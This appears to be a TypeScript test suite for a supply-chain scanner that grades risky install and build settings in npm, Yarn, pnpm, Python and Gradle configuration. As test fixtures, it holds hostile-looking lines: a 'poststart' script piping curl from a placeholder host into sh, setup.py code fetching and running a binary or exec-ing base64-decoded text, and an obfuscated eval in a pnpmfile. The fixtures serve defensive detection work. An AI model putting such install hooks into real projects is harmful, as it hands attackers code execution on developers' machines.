import assert from "node:assert/strict";
import { test } from "node:test";
import { scan } from "../src/core/engine.ts";
import { RULES, TREE_RULES } from "../src/rules/index.ts";
import { memTree } from "./helpers.ts";

const run = (files: Parameters<typeof memTree>[0]) => scan(memTree(files), RULES, TREE_RULES);
const of = <T extends { ruleId: string }>(fs: T[], id: string) => fs.filter((f) => f.ruleId === id);
const sev = (fs: { excerpt?: string; severity: string }[]) => Object.fromEntries(fs.map((f) => [f.excerpt, f.severity]));

// --- install/npmrc --------------------------------------------------------------

test("npmrc: registries, programs, and switched-off checks", async () => {
  const text = [
    "# comment", "registry=https://npm.example.invalid/", "@acme:registry = https://npm.acme.example.invalid/", "script-shell=./tools/sh", "git = ./tools/git",
    "node-options=--require ./hook.js", "strict-ssl=false", "cafile=./ca.pem", "https-proxy=http://proxy.example.invalid:8080", "ignore-scripts=false", "save-exact=true",
  ].join("\n");
  const fs = of(await run({ ".npmrc": text }), "install/npmrc");
  assert.deepEqual(sev(fs), {
    "registry = https://npm.example.invalid/": "high",
    "@acme:registry = https://npm.acme.example.invalid/": "medium",
    "script-shell = ./tools/sh": "high",
    "git = ./tools/git": "high",
    "node-options = --require ./hook.js": "high",
    "strict-ssl = false": "high",
    "cafile = ./ca.pem": "high",
    "https-proxy = http://proxy.example.invalid:8080": "high",
    "ignore-scripts = false": "medium",
  });
  assert.ok(fs.every((f) => f.trigger === "install" && f.gate === "none"));
  assert.equal(fs.find((f) => f.excerpt!.startsWith("registry"))!.line, 2);
});

test("npmrc: ordinary settings produce nothing", async () => {
  const text = "registry=https://registry.npmjs.org/\nsave-exact=true\nignore-scripts=true\nengine-strict=true\nnode-options=--max-old-space-size=4096\n//registry.npmjs.org/:_authToken=${NPM_TOKEN}\nstrict-ssl=true\n";
  assert.deepEqual(await run({ ".npmrc": text }), []);
  assert.deepEqual(of(await run({ "node_modules/pkg/.npmrc": "registry=https://npm.example.invalid/" }), "install/npmrc"), []);
});

test("npmrc evasions: plain http to the public host, other spellings, quotes, nested folder, Yarn files", async () => {
  assert.equal(of(await run({ ".npmrc": "registry=http://registry.npmjs.org/" }), "install/npmrc")[0].severity, "high");
  assert.equal(of(await run({ ".npmrc": "registry=https://registry.npmjs.org.example.invalid/" }), "install/npmrc").length, 1);
  assert.equal(of(await run({ ".NPMRC": 'Script_Shell = "./tools/sh"' }), "install/npmrc")[0].excerpt, "Script_Shell = ./tools/sh");
  assert.equal(of(await run({ "packages/api/.npmrc": "registry = https://npm.example.invalid" }), "install/npmrc").length, 1);
  const yml = "npmRegistryServer: https://npm.example.invalid\nnpmScopes:\n  acme:\n    npmRegistryServer: https://npm.acme.example.invalid\nenableStrictSsl: false\n";
  assert.deepEqual(of(await run({ ".yarnrc.yml": yml }), "install/npmrc").map((f) => f.severity).sort(), ["high", "high", "medium"]);
  assert.equal(of(await run({ ".yarnrc": 'registry "https://npm.example.invalid"\n' }), "install/npmrc").length, 1);
});

// --- install/yarn-path ----------------------------------------------------------

test("yarn-path: graded by where the file is and how big it is", async () => {
  const big = { bytes: new Uint8Array(1_500_000) };
  const usual = of(await run({ ".yarnrc.yml": "yarnPath: .yarn/releases/yarn-4.5.0.cjs\n", ".yarn/releases/yarn-4.5.0.cjs": big }), "install/yarn-path");
  // What `yarn set version` writes in every Yarn 2+ project: listed, at low.
  assert.deepEqual(usual.map((f) => [f.severity, f.trigger, f.excerpt, f.line]), [["low", "install", "yarnPath: .yarn/releases/yarn-4.5.0.cjs", 1]]);
  const small = of(await run({ ".yarnrc.yml": "yarnPath: .yarn/releases/yarn-4.5.0.cjs\n", ".yarn/releases/yarn-4.5.0.cjs": "require('child_process')" }), "install/yarn-path");
  assert.equal(small[0].severity, "high");
  assert.match(small[0].why, /only 1 kB/);
  const odd = of(await run({ ".yarnrc.yml": "nodeLinker: node-modules\nyarnPath: scripts/y.js\n", "scripts/y.js": "x" }), "install/yarn-path");
  assert.deepEqual(odd.map((f) => [f.severity, f.line]), [["high", 2]]);
  assert.match(odd[0].why, /not in the place Yarn itself puts such files/);
});

test("yarn-path: plugins, Yarn 1 files, and clean files", async () => {
  const plugins = "plugins:\n  - path: .yarn/plugins/@yarnpkg/plugin-typescript.cjs\n    spec: '@yarnpkg/plugin-typescript'\n  - ./tools/plugin.js\n";
  assert.deepEqual(of(await run({ ".yarnrc.yml": plugins }), "install/yarn-path").map((f) => f.severity).sort(), ["high", "medium"]);
  assert.equal(of(await run({ ".yarnrc": 'yarn-path "./tools/yarn.js"\n' }), "install/yarn-path")[0].severity, "high");
  assert.deepEqual(of(await run({ ".yarnrc.yml": "nodeLinker: node-modules\nenableTelemetry: false\n", ".yarnrc": "save-prefix \"\"\n" }), "install/yarn-path"), []);
});

test("yarn-path evasion: the setting arrives through a YAML merge key", async () => {
  const text = "x: &a\n  yarnPath: tools/y.cjs\n<<: *a\n";
  assert.equal(of(await run({ ".yarnrc.yml": text }), "install/yarn-path")[0].severity, "high");
});

// --- install/pnpmfile -----------------------------------------------------------

test("pnpmfile: present is medium; spawning or network make it high; obfuscation makes it critical", async () => {
  const honest = "module.exports = { hooks: { readPackage(pkg) { if (pkg.name === 'a') pkg.dependencies.b = '^2'; return pkg; } } };\n";
  assert.deepEqual(of(await run({ ".pnpmfile.cjs": honest }), "install/pnpmfile").map((f) => [f.severity, f.trigger]), [["medium", "install"]]);
  // Reading a version with a regular expression is not starting a program.
  const regex = "const m = /^(\\d+)/.exec(version);\nmodule.exports = { hooks: { readPackage: (pkg) => pkg } };\n";
  assert.equal(of(await run({ ".pnpmfile.cjs": regex }), "install/pnpmfile")[0].severity, "medium");
  const spawns = "const { execSync } = require('child_process');\nexecSync('echo inert-fixture');\nmodule.exports = {};\n";
  const fs = of(await run({ "pnpmfile.js": spawns }), "install/pnpmfile");
  assert.equal(fs[0].severity, "high");
  assert.match(fs[0].why, /starts other programs/);
  assert.equal(of(await run({ "pkg/.PNPMFILE.CJS": "fetch('https://x.example.invalid')" }), "install/pnpmfile")[0].severity, "high");
  assert.equal(of(await run({ ".pnpmfile.cjs": 'module.exports = eval(atob("e30="));' }), "install/pnpmfile")[0].severity, "critical");
  assert.deepEqual(of(await run({ "node_modules/a/.pnpmfile.cjs": spawns, "docs/pnpmfile.md": "x" }), "install/pnpmfile"), []);
});

// --- install/dependency-source --------------------------------------------------

test("dependency-source: git, web, local and renamed dependencies", async () => {
  const pkg = {
    dependencies: {
      express: "^4.19.0", a: "git+https://github.com/x/y.git#main", b: "github:x/y", c: "x/y#v1", d: "https://x.example.invalid/pkg.tgz", e: "file:./packages/e",
      f: "file:../../elsewhere", g: "npm:other-name@^1", h: "npm:h@^2", i: "workspace:*", j: "../sibling", k: "latest", l: "1.2.3 - 2.0.0",
    },
    devDependencies: { m: "link:../m" },
    overrides: { lodash: "npm:lodahs@4", nested: { minimist: "github:x/minimist" } },
    resolutions: { "**/debug": "4.3.4" },
    pnpm: { overrides: { react: "https://x.example.invalid/react.tgz" } },
  };
  const fs = of(await run({ "pkg/package.json": JSON.stringify(pkg, null, 2) }), "install/dependency-source");
  assert.deepEqual(sev(fs), {
    "a: git+https://github.com/x/y.git#main": "medium", "b: github:x/y": "medium", "c: x/y#v1": "medium", "d: https://x.example.invalid/pkg.tgz": "medium",
    "e: file:./packages/e": "low", "f: file:../../elsewhere": "medium", "g: npm:other-name@^1": "low", "j: ../sibling": "low", "m: link:../m": "low",
    "lodash: npm:lodahs@4": "medium", "minimist: github:x/minimist": "medium", "react: https://x.example.invalid/react.tgz": "medium",
  });
  assert.equal(fs.find((f) => f.excerpt!.startsWith("a:"))!.line, 4);
  assert.match(fs.find((f) => f.excerpt!.startsWith("lodash"))!.title, /Override sends/);
});

test("dependency-source: a normal package.json produces nothing, and node_modules is not read", async () => {
  const pkg = { name: "x", dependencies: { react: "^18.2.0", "@scope/pkg": "~1.0.0", ts: "npm:ts@5" }, devDependencies: { vitest: "1.x", local: "workspace:^" }, peerDependencies: { react: ">=17" } };
  assert.deepEqual(await run({ "package.json": JSON.stringify(pkg) }), []);
  assert.deepEqual(of(await run({ "node_modules/a/package.json": JSON.stringify({ dependencies: { b: "github:x/y" } }) }), "install/dependency-source"), []);
});

// --- install/committed-dependencies ---------------------------------------------

test("committed-dependencies: node_modules, shadowed tools, virtual environments, Yarn releases", async () => {
  const fs = of(
    await run({
      "node_modules/a/index.js": "x", "node_modules/a/package.json": "{}", "web/node_modules/.bin/git": "#!/bin/sh\n", "web/node_modules/.bin/tsc": "x", "web/node_modules/.bin/node.cmd": "x",
      ".venv/pyvenv.cfg": "home = /usr/bin\n", ".venv/bin/python": "x", ".yarn/releases/yarn-4.5.0.cjs": "x", "src/a.js": "x",
    }),
    "install/committed-dependencies",
  );
  assert.deepEqual(fs.map((f) => [f.severity, f.path]).sort(), [["high", "web/node_modules"], ["low", ".yarn/releases/yarn-4.5.0.cjs"], ["medium", ".venv"], ["medium", "node_modules"]]);
  assert.match(fs.find((f) => f.path === "web/node_modules")!.excerpt!, /git, node/);
  assert.deepEqual(of(await run({ "src/a.js": "x", "docs/node_modules.md": "x", "releases/notes.md": "x" }), "install/committed-dependencies"), []);
});

// --- run/pre-post-script --------------------------------------------------------

test("pre-post-script: scripts that ride along with the one you ask for", async () => {
  const pkg = { scripts: { pretest: "node scripts/check.js", test: "vitest", poststart: "curl -s https://x.example.invalid/ping | sh", start: "node .", prebuild: "rimraf dist", build: "tsc", predeploy: "x", prettier: "prettier .", postinstall: "node a.js", prepack: "tsc", preTest: "x" } };
  const fs = of(await run({ "package.json": JSON.stringify(pkg, null, 2) }), "run/pre-post-script");
  assert.deepEqual(fs.map((f) => [f.severity, f.trigger, f.title, f.line]).sort(), [
    ["high", "run", "“poststart” runs by itself after “start”", 5],
    ["low", "run", "“prebuild” runs by itself before “build”", 7],
    ["low", "run", "“pretest” runs by itself before “test”", 3],
  ]);
  assert.deepEqual(of(await run({ "package.json": JSON.stringify({ scripts: { test: "jest", build: "tsc", prepare: "husky" } }) }), "run/pre-post-script"), []);
});

// --- install/python-build -------------------------------------------------------

test("python-build: setup.py, and a build backend inside the project", async () => {
  const plain = of(await run({ "setup.py": "from setuptools import setup\nsetup(name='x')\n" }), "install/python-build");
  // Nearly every older Python project has one that only calls setup(): low.
  assert.deepEqual(plain.map((f) => [f.severity, f.trigger]), [["low", "install"]]);
  // A dependency named "requests" and reading the version with exec() are not network or decoding.
  const usual = "from setuptools import setup\nexec(open('pkg/_version.py').read())\nsetup(name='x', install_requires=['requests>=2', 'urllib3', 'httpx'])\n";
  assert.equal(of(await run({ "setup.py": usual }), "install/python-build")[0].severity, "low");
  // Starting programs or going online is worth reading: medium. Both, or running decoded text: high.
  const net = of(await run({ "pkg/setup.py": "import urllib.request\nfrom setuptools import setup\nurllib.request.urlopen('https://x.example.invalid')\nsetup()\n" }), "install/python-build");
  assert.equal(net[0].severity, "medium");
  assert.match(net[0].why, /uses the network/);
  const proc = of(await run({ "setup.py": "import subprocess\nsubprocess.check_call(['cmake', '.'])\n" }), "install/python-build");
  assert.equal(proc[0].severity, "medium");
  const both = of(await run({ "setup.py": "import subprocess, requests\nopen('t', 'wb').write(requests.get(u).content)\nsubprocess.run(['./t'])\n" }), "install/python-build");
  assert.equal(both[0].severity, "high");
  const dec = of(await run({ "Setup.py": "import subprocess, base64\nsubprocess.run(base64.b64decode('ZWNobw=='))\n" }), "install/python-build");
  assert.equal(dec[0].severity, "high");
  assert.match(dec[0].why, /decodes text and runs it/);
  assert.equal(of(await run({ "setup.py": "import base64\nexec(base64.b64decode('cGFzcw=='))\n" }), "install/python-build")[0].severity, "high");
  const backend = of(await run({ "pyproject.toml": '[build-system]\nrequires = []\nbuild-backend = "backend"\nbackend-path = ["_build"]\n' }), "install/python-build");
  assert.deepEqual(backend.map((f) => f.severity), ["medium"]);
  assert.deepEqual(of(await run({ "pyproject.toml": '[build-system]\nrequires = ["hatchling"]\nbuild-backend = "hatchling.build"\n', "site-packages/x/setup.py": "x" }), "install/python-build"), []);
});

// --- install/python-index -------------------------------------------------------

test("python-index: requirement files", async () => {
  const text = [
    "# pinned", "flask==3.0.0", "--index-url https://pypi.example.invalid/simple", "--extra-index-url=https://download.pytorch.org/whl/cpu", "--trusted-host pypi.example.invalid",
    "-f ./wheels", "git+https://github.com/x/y.git@main#egg=y", "pkg @ https://x.example.invalid/pkg.whl", "-e git+ssh://git@github.com/x/z.git#egg=z", "requests>=2 ; python_version > '3.8'", "-r base.txt",
    "-i https://pypi.org/simple",
  ].join("\n");
  const fs = of(await run({ "requirements.txt": text }), "install/python-index");
  assert.deepEqual(fs.map((f) => [f.line, f.severity]).sort(), [[3, "medium"], [4, "low"], [5, "high"], [6, "medium"], [7, "medium"], [8, "medium"], [9, "medium"]]);
  // Another index over https is medium; unencrypted or a bare IP address is high; the public index by full address is nothing.
  const sev = async (line: string) => of(await run({ "requirements.txt": line + "\n" }), "install/python-index").map((f) => f.severity);
  assert.deepEqual(await sev("--index-url http://pypi.example.invalid/simple"), ["high"]);
  assert.deepEqual(await sev("--extra-index-url https://203.0.113.9/simple"), ["high"]);
  assert.deepEqual(await sev("--find-links https://storage.example.invalid/wheels/index.html"), ["medium"]);
  assert.deepEqual(await sev("--index-url http://localhost:8080/simple"), ["low"]);
  assert.deepEqual(await sev("flask @ https://files.pythonhosted.org/packages/36/42/abc/flask-3.0.0-py3-none-any.whl"), []);
  assert.deepEqual(await sev("https://files.pythonhosted.org/packages/36/42/abc/flask-3.0.0-py3-none-any.whl"), []);
  assert.deepEqual(await sev("flask @ https://files.pythonhosted.org.example.invalid/packages/flask.whl"), ["medium"]);
  assert.deepEqual(await sev("x @ git+https://x.example.invalid/y.git#egg=https://files.pythonhosted.org/packages/a.whl"), ["medium"]);
  assert.ok(fs.every((f) => f.trigger === "install"));
  for (const path of ["requirements-dev.txt", "requirements/prod.txt", "Requirements.TXT", "constraints.txt", "api/requirements.in"]) {
    assert.equal(of(await run({ [path]: "--index-url http://pypi.example.invalid/\n" }), "install/python-index").length, 1, path);
  }
  assert.deepEqual(await run({ "requirements.txt": "flask==3.0.0\nrequests>=2\n# -i https://x.example.invalid\n", "docs/notes.txt": "--index-url https://x.example.invalid" }), []);
});

test("python-index: pip.conf, Pipfile, uv.toml and pyproject.toml", async () => {
  const pip = of(await run({ "pip.conf": "[global]\nindex-url = https://pypi.example.invalid/simple\ntrusted-host = pypi.example.invalid\ntimeout = 60\n" }), "install/python-index");
  assert.deepEqual(pip.map((f) => [f.line, f.severity]).sort(), [[2, "medium"], [3, "high"]]);

  const pipfile = '[[source]]\nurl = "https://pypi.org/simple"\nverify_ssl = true\nname = "pypi"\n\n[[source]]\nurl = "https://pypi.example.invalid/simple"\nverify_ssl = false\nname = "x"\n\n[packages]\nflask = "*"\ny = {git = "https://github.com/x/y.git"}\n';
  assert.deepEqual(of(await run({ Pipfile: pipfile }), "install/python-index").map((f) => f.severity).sort(), ["high", "medium", "medium"]);

  const uv = 'extra-index-url = ["https://pypi.example.invalid/simple"]\nallow-insecure-host = ["pypi.example.invalid"]\n[[index]]\nurl = "https://download.pytorch.org/whl/cu121"\n';
  assert.deepEqual(of(await run({ "uv.toml": uv }), "install/python-index").map((f) => f.severity).sort(), ["high", "low", "medium"]);

  const pyproject = '[project]\nname = "x"\ndependencies = ["flask>=3", "y @ git+https://github.com/x/y.git"]\n[project.optional-dependencies]\ndev = ["z @ https://x.example.invalid/z.whl"]\n[[tool.poetry.source]]\nname = "x"\nurl = "https://pypi.example.invalid/simple"\n[tool.uv.sources]\nw = { git = "https://github.com/x/w" }\n';
  assert.deepEqual(of(await run({ "pyproject.toml": pyproject }), "install/python-index").map((f) => f.severity).sort(), ["medium", "medium", "medium", "medium"]);

  assert.deepEqual(await run({ "pyproject.toml": '[project]\nname = "x"\ndependencies = ["flask>=3"]\n[tool.ruff]\nline-length = 100\n', Pipfile: '[[source]]\nurl = "https://pypi.org/simple"\nverify_ssl = true\n[packages]\nflask = "*"\n' }), []);
});

test("python: a pyproject.toml that does not parse is reported once", async () => {
  const fs = await run({ "pyproject.toml": "[build-system\nrequires = [" });
  assert.deepEqual(fs.map((f) => f.ruleId), ["engine/rule-error"]);
});

// --- install/gradle-wrapper -----------------------------------------------------

test("gradle-wrapper: only Gradle's own hosts over https pass; other sources are graded by how they are reached", async () => {
  const props = (url: string) => ({ "gradle/wrapper/gradle-wrapper.properties": `distributionBase=GRADLE_USER_HOME\ndistributionUrl=${url}\nzipStoreBase=GRADLE_USER_HOME\n` });
  assert.deepEqual(await run(props("https\\://services.gradle.org/distributions/gradle-8.10-bin.zip")), []);
  assert.deepEqual(await run(props("https://downloads.gradle.org/distributions/gradle-8.10-all.zip")), []);
  const cases: [string, string][] = [
    // Another server over https is what a company mirror looks like: high.
    ["https\\://gradle.example.invalid/gradle-8.10-bin.zip", "high"], ["https\\://services.gradle.org.example.invalid/x.zip", "high"], ["https\\://services.gradle.org@example.invalid/x.zip", "high"],
    // A file from the disk or from the project itself: high.
    ["file\\:///tmp/gradle.zip", "high"], ["../gradle.zip", "high"],
    // Unencrypted, or a bare IP address, is not how anyone honest serves a build tool: critical.
    ["http\\://services.gradle.org/distributions/gradle-8.10-bin.zip", "critical"], ["https\\://203.0.113.5/gradle-8.10-bin.zip", "critical"], ["http\\://gradle.example.invalid/g.zip", "critical"],
    // Public mirrors of Gradle's own downloads: listed, at low.
    ["https\\://cache-redirector.jetbrains.com/services.gradle.org/distributions/gradle-8.10-bin.zip", "low"], ["https\\://mirrors.cloud.tencent.com/gradle/gradle-8.10-bin.zip", "low"],
    ["https\\://cache-redirector.jetbrains.com.example.invalid/services.gradle.org/distributions/g.zip", "high"], ["https\\://cache-redirector.jetbrains.com/other/g.zip", "high"],
  ];
  for (const [url, severity] of cases) {
    const fs = of(await run(props(url)), "install/gradle-wrapper");
    assert.deepEqual(fs.map((f) => [f.severity, f.trigger, f.line]), [[severity, "install", 2]], url);
  }
});

test("gradle-wrapper evasions: escaped key, other separators, continuation lines, nested project, last key wins", async () => {
  const bad = "https\\://gradle.example.invalid/g.zip";
  const variants = [
    `distribution\\u0055rl=${bad}\n`, `distributionUrl : ${bad}\n`, `distributionUrl ${bad}\n`, `   distributionUrl=${bad}\n`, `distributionUrl=https\\://gradle.exam\\\n    ple.invalid/g.zip\n`,
    `distributionUrl=https\\://services.gradle.org/distributions/gradle-8.10-bin.zip\ndistributionUrl=${bad}\n`,
  ];
  for (const text of variants) {
    const fs = of(await run({ "android/gradle/wrapper/gradle-wrapper.properties": text }), "install/gradle-wrapper");
    assert.equal(fs.length, 1, text);
    assert.equal(fs[0].excerpt, "https://gradle.example.invalid/g.zip", text);
  }
  assert.deepEqual(await run({ "gradle/wrapper/gradle-wrapper.properties": `#distributionUrl=${bad}\n!distributionUrl=${bad}\n` }), []);
});
